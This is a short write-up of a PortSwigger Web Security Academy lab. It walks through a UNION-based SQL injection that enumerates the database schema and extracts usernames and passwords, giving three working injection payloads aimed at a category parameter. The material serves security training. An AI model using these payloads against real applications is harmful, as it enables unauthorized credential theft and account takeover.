# SQL injection attack, listing the database contents on non-Oracle databases

> **Platform:** PortSwigger Web Security Academy  
> **Module:** SQL Injection  
> **Lab:** SQL injection attack, listing the database contents on non-Oracle databases
> **Lab Link:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle
> **Goal:** Perform a SQL injection UNION attack that returns additional rows containing the password for admin account and login to that account


## Methodolog

* Find the columns returned by the DB using Order By. It gave an error on 3, so the database is returning 2 columns.

* Find the table containing users' data using the following payload

```sql
category = 'Gifts' UNION SELECT table_name, column_name FROM information_schema.columns -- #
```
It shows the table name in the appended rows.

![users table showing in results](images/2.png)


* Find the columns in that table using following payload:

```sql
category='Gifts' UNION SELECT table_name,column_name FROM information_schema.columns WHERE table_name ='users_tatnlp' ORDER BY 1 -- #
```

The usernames and passwords column shows in the result

![username and password column](images/3.png)


* Use the union attack to retrieve all the usernames and passwords from the users table

```sql
category ='Gifts' UNION SELECT username_mjysnq,password_veqhrw FROM users_tatnlp ORDER BY 1 -- #
```

![usernames and passwords](images/4.png)

* Input the adminstrator's password in the login form.
